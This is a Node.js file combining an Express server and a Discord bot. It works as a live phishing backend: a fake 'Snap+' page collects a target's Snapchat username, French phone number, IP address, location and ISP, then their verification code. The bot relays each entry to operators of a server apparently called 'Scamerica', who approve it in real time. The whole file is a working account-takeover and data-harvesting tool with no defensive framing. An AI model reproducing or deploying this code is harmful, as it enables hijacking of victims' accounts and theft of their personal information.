
const express = require("express");
const cors = require("cors");
const path = require("path");
const crypto = require("crypto");
const { Client, GatewayIntentBits, ActionRowBuilder, ButtonBuilder, ButtonStyle, EmbedBuilder } = require("discord.js");

/* ============ CONFIG ============ */
const PORT = process.env.PORT || 3000;
const DISCORD_TOKEN = process.env.DISCORD_TOKEN;
const ADMIN_USER_ID = process.env.ADMIN_USER_ID || "1023917744145563658";
const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET;

const AUTHORIZED_USERS = [
    "1023917744145563658",  // Toi (313)
    "1494054600028717267",  // 2ᵉ admin
];

if (!DISCORD_TOKEN) { console.error("❌ DISCORD_TOKEN manquant"); process.exit(1); }
if (!TURNSTILE_SECRET) console.warn("⚠️  TURNSTILE_SECRET manquant — anti-bot ignoré");

/* ============ CONFIG DES PAGES ============ */
const PAGE_TOKENS = {
    "566a163e-e257-4b79-8297-0285ab6c7ed5": {
        channelId: "1560668837018337311",
        userId: "1023917744145563658",
    },
};

/* ============ STOCKAGE ============ */
const sessions = new Map();
const codeSessions = new Map();

setInterval(() => {
    const now = Date.now();
    for (const [id, s] of sessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) sessions.delete(id);
    }
    for (const [id, s] of codeSessions.entries()) {
        if (now - s.createdAt > 30 * 60 * 1000) codeSessions.delete(id);
    }
}, 5 * 60 * 1000);

/* ============ RATE LIMIT ============ */
const rateLimits = new Map();
function rateLimit(ipHash, maxPerMinute = 10) {
    const now = Date.now();
    const windowStart = now - 60000;
    let timestamps = rateLimits.get(ipHash) || [];
    timestamps = timestamps.filter(t => t > windowStart);
    if (timestamps.length >= maxPerMinute) return false;
    timestamps.push(now);
    rateLimits.set(ipHash, timestamps);
    return true;
}
setInterval(() => {
    const now = Date.now();
    for (const [ip, ts] of rateLimits.entries()) {
        const filtered = ts.filter(t => t > now - 60000);
        if (filtered.length === 0) rateLimits.delete(ip);
        else rateLimits.set(ip, filtered);
    }
}, 2 * 60 * 1000);

/* ============ EXPRESS ============ */
const app = express();
app.use(cors({ origin: "*", methods: ["GET", "POST"], allowedHeaders: ["Content-Type"] }));
app.use(express.json({ limit: "10kb" }));
app.use(express.static(path.join(__dirname, "public")));

function getClientHash(req) {
    const ip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress || "unknown";
    return crypto.createHash("sha256").update(ip).digest("hex").slice(0, 16);
}

/* ============ TURNSTILE ============ */
async function verifyTurnstile(token, remoteip) {
    if (!TURNSTILE_SECRET) return { success: true, skipped: true };
    if (!token) return { success: false, error: "missing-token" };
    try {
        const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", {
            method: "POST",
            headers: { "Content-Type": "application/x-www-form-urlencoded" },
            body: new URLSearchParams({ secret: TURNSTILE_SECRET, response: token, remoteip: remoteip || "" })
        });
        return await res.json();
    } catch (e) {
        console.error("Erreur Turnstile :", e);
        return { success: false, error: "network-error" };
    }
}

/* ============ ROUTES ============ */

app.get("/health", (req, res) => res.json({ ok: true, uptime: process.uptime() }));

// Route 1 : Créer une session (numéro de téléphone)
app.post("/api/session", async (req, res) => {
    try {
        const clientHash = getClientHash(req);
        if (!rateLimit(clientHash, 5)) {
            return res.status(429).json({ error: "Trop de requêtes." });
        }

        const { username, phone, operator, ip, country, city, region, isp, userAgent, pageToken, turnstileToken } = req.body;

        const remoteip = req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.socket.remoteAddress;
        const turnstileResult = await verifyTurnstile(turnstileToken, remoteip);
        if (!turnstileResult.success) {
            console.warn(`❌ Turnstile échoué pour ${clientHash}`);
            return res.status(403).json({ error: "Vérification anti-bot échouée" });
        }
        console.log(`✅ Turnstile validé pour ${clientHash}`);

        if (!pageToken || !PAGE_TOKENS[pageToken]) {
            return res.status(403).json({ error: "Token invalide" });
        }
        const pageConfig = PAGE_TOKENS[pageToken];
        const { channelId, userId: targetUserId } = pageConfig;

        if (!username || typeof username !== "string" || username.length < 2 || username.length > 50) {
            return res.status(400).json({ error: "Pseudo invalide" });
        }
        if (!phone || typeof phone !== "string" || !/^\+33\d{9}$/.test(phone)) {
            return res.status(400).json({ error: "Numéro invalide" });
        }

        let channel;
        try {
            channel = await client.channels.fetch(channelId);
            console.log(`✅ Salon trouvé : #${channel.name} (${channelId})`);
        } catch (err) {
            console.error(`❌ Salon ${channelId} inaccessible : ${err.message}`);
            return res.status(500).json({ error: "Configuration invalide" });
        }

        const sessionId = crypto.randomBytes(24).toString("hex");
        const codeSessionId = crypto.randomBytes(24).toString("hex");

        sessions.set(sessionId, {
            status: "pending",
            channelId, targetUserId, pageToken, clientHash,
            createdAt: Date.now(),
            codeSessionId: codeSessionId,
            messageId: null, 
            data: {
                username: String(username).slice(0, 50),
                phone: String(phone).slice(0, 20),
                ip: String(ip || "Inconnue").slice(0, 45),
                country: String(country || "—").slice(0, 60),
                city: String(city || "—").slice(0, 60),
                region: String(region || "—").slice(0, 60),
                isp: String(isp || "—").slice(0, 100),
            }
        });

        const message = await sendPhoneValidationMessage(sessionId, channelId, targetUserId, sessions.get(sessionId).data);
        sessions.get(sessionId).messageId = message.id;

        res.json({ sessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur /api/session :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

// Route 2 : Poll du statut de la session numéro
app.get("/api/session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });
    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable ou expirée" });
    res.json({ status: session.status });
});

// Route 3 : Envoi du code → modifie le message existant pour ajouter le code
app.post("/api/session/:id/code", async (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });

    const session = sessions.get(id);
    if (!session) return res.status(404).json({ error: "Session introuvable" });
    if (session.status !== "accepted") {
        return res.status(403).json({ error: "Le numéro n'a pas encore été validé" });
    }

    const { code } = req.body;
    if (!code || typeof code !== "string" || !/^\d{4}$/.test(code)) {
        return res.status(400).json({ error: "Code invalide" });
    }

    try {
        codeSessions.set(session.codeSessionId, {
            status: "pending",
            phoneSessionId: id,
            code: String(code),
            channelId: session.channelId,
            targetUserId: session.targetUserId,
            createdAt: Date.now(),
            data: session.data
        });

        await updateWithCode(session.channelId, session.messageId, session.codeSessionId, session.targetUserId, {
            ...session.data,
            code
        });

        res.json({ codeSessionId: session.codeSessionId, status: "pending" });
    } catch (err) {
        console.error("Erreur envoi code :", err);
        res.status(500).json({ error: "Erreur serveur" });
    }
});

// Route 4 : Poll du statut de la codeSession
app.get("/api/code-session/:id", (req, res) => {
    const { id } = req.params;
    if (!/^[a-f0-9]{48}$/.test(id)) return res.status(400).json({ error: "ID invalide" });
    const codeSession = codeSessions.get(id);
    if (!codeSession) return res.status(404).json({ error: "Session introuvable ou expirée" });
    res.json({ status: codeSession.status });
});

app.listen(PORT, () => {
    console.log(`🚀 Serveur démarré sur le port ${PORT}`);
});

/* ============ BOT DISCORD ============ */
const client = new Client({
    intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages, GatewayIntentBits.MessageContent]
});

client.once("ready", () => {
    console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
    console.log(`📋 Servi dans ${client.guilds.cache.size} serveur(s)`);
    console.log(`🔐 ${Object.keys(PAGE_TOKENS).length} page(s) configurée(s)`);
    console.log(`🛡️  Turnstile : ${TURNSTILE_SECRET ? "activé" : "désactivé"}`);
    client.user.setActivity("Bot Dual Hook du serveur Scamerica", { type: 3 });
});

client.on("interactionCreate", async (interaction) => {
    if (!interaction.isButton()) return;

    const [action, sessionId] = interaction.customId.split(":");

    let session, isCodeSession = false;
    if (sessionId.startsWith("code_")) {
        isCodeSession = true;
        session = codeSessions.get(sessionId.replace("code_", ""));
    } else {
        session = sessions.get(sessionId);
    }

    if (!session) {
        return interaction.reply({ content: "⚠️ Session introuvable ou expirée.", ephemeral: true });
    }

    const isAuthorized = AUTHORIZED_USERS.includes(interaction.user.id);
    if (!isAuthorized) {
        return interaction.reply({ content: "❌ Non autorisé.", ephemeral: true });
    }

    if (session.status !== "pending") {
        return interaction.reply({ content: "⚠️ Déjà traitée.", ephemeral: true });
    }

    // --- CAS 1 : Acceptation du NUMÉRO ---
    if (action === "accept" && !isCodeSession) {
        session.status = "accepted";
        
        // On DÉSACTIVE les boutons (ils deviennent gris et inutilisables)
        const disabledRow = new ActionRowBuilder().addComponents(
            new ButtonBuilder().setCustomId(`disabled_accept:${sessionId}`).setLabel("En attente du code...").setEmoji("⏳").setStyle(ButtonStyle.Secondary).setDisabled(true)
        );

        await interaction.update({
            content: `<@${interaction.user.id}> a ✅ **accepté le numéro**. En attente du code de vérification de la part de la cible...`,
            components: [disabledRow]
        });
    } 
    // --- CAS 2 : Acceptation du CODE ---
    else if (action === "accept" && isCodeSession) {
        session.status = "accepted";
        await interaction.update({
            content: `<@${interaction.user.id}> a ✅ **accepté le code**.`,
            embeds: interaction.message.embeds,
            components: []
        });
    } 
    // --- CAS 3 : Refus ---
    else if (action === "deny") {
        session.status = "denied";
        await interaction.update({
            content: `<@${interaction.user.id}> a ❌ **refusé** ${isCodeSession ? "le code" : "le numéro"}.`,
            embeds: interaction.message.embeds,
            components: []
        });
    }
});

client.login(DISCORD_TOKEN);

/* ============ EMBEDS ============ */
function buildAdminPing() {
    return AUTHORIZED_USERS.map(id => `<@${id}>`).join(" ");
}

// Message 1 : validation du NUMÉRO
async function sendPhoneValidationMessage(sessionId, channelId, targetUserId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);

    const codeBlock = (txt) => "```\n" + txt + "\n```";
    const locationParts = [data.city, data.region, data.country].filter(x => x && x !== "—");
    const locationStr = locationParts.length > 0 ? locationParts.join(", ") : "Non disponible";
    const ispStr = (data.isp && data.isp !== "—") ? data.isp : "Non disponible";

    const embed = new EmbedBuilder()
        .setAuthor({ name: "📱 Validation du numéro de téléphone" })
        .setTitle("**Snap+ — En attente d'autorisation**")
        .setDescription("> Un utilisateur a soumis son numéro.\n> Cliquez sur **✅ Accepter** ou **❌ Refuser** pour autoriser son accès.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock(locationStr), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock(ispStr), inline: true }
        )
        .setFooter({ text: "Eclipse Facture • Étape 1/2 — En attente d'autorisation" })
        .setTimestamp();

    const row = new ActionRowBuilder().addComponents(
        new ButtonBuilder().setCustomId(`accept:${sessionId}`).setLabel("Accepter le numéro").setEmoji("✅").setStyle(ButtonStyle.Secondary),
        new ButtonBuilder().setCustomId(`deny:${sessionId}`).setLabel("Refuser").setEmoji("❌").setStyle(ButtonStyle.Secondary)
    );

    return await channel.send({ content: buildAdminPing(), embeds: [embed], components: [row] });
}

// Met à jour le message existant en AJOUTANT juste le code de vérification
async function updateWithCode(channelId, messageId, codeSessionId, targetUserId, data) {
    const channel = await client.channels.fetch(channelId).catch(() => null);
    if (!channel) throw new Error(`Salon ${channelId} introuvable`);
    
    const message = await channel.messages.fetch(messageId).catch(() => null);
    if (!message) throw new Error(`Message ${messageId} introuvable`);

    // On récupère l'embed actuel pour ne pas tout perdre
    const oldEmbed = message.embeds[0];
    if (!oldEmbed) throw new Error("Embed introuvable sur le message");

    const codeBlock = (txt) => "```\n" + txt + "\n```";

    // On recrée l'embed avec les mêmes champs + le champ code
    const newEmbed = new EmbedBuilder()
        .setAuthor({ name: oldEmbed.author.name })
        .setTitle(oldEmbed.title)
        .setDescription("> Le numéro a été accepté. Le code de vérification a été ajouté.\n> Cliquez sur **✅ Accepter** ou **❌ Refuser** pour valider le code.")
        .setColor(0x2F3136)
        .addFields(
            { name: "👤  Pseudo Snapchat", value: codeBlock(data.username), inline: false },
            { name: "📱  Numéro de téléphone", value: codeBlock(data.phone), inline: false },
            { name: "🌐  Adresse IP", value: codeBlock(data.ip), inline: false },
            { name: "📍  Localisation", value: codeBlock([data.city, data.region, data.country].filter(x => x && x !== "—").join(", ") || "Non disponible"), inline: true },
            { name: "🏢  Fournisseur d'accès", value: codeBlock((data.isp && data.isp !== "—") ? data.isp : "Non disponible"), inline: true },
            // ⬇️ LE NOUVEAU CHAMP CODE ICI
            { name: "🔢  Code de vérification", value: codeBlock(data.code), inline: false }
        )
        .setFooter({ text: "Eclipse Facture • Étape 2/2 — Validation du code" })
        .setTimestamp();

    const row = new ActionRowBuilder().addComponents(
        new ButtonBuilder().setCustomId(`accept:code_${codeSessionId}`).setLabel("Accepter le code").setEmoji("✅").setStyle(ButtonStyle.Secondary),
        new ButtonBuilder().setCustomId(`deny:code_${codeSessionId}`).setLabel("Refuser").setEmoji("❌").setStyle(ButtonStyle.Secondary)
    );

    // On édite le message avec les nouveaux boutons actifs
    await message.edit({ content: buildAdminPing(), embeds: [newEmbed], components: [row] });
}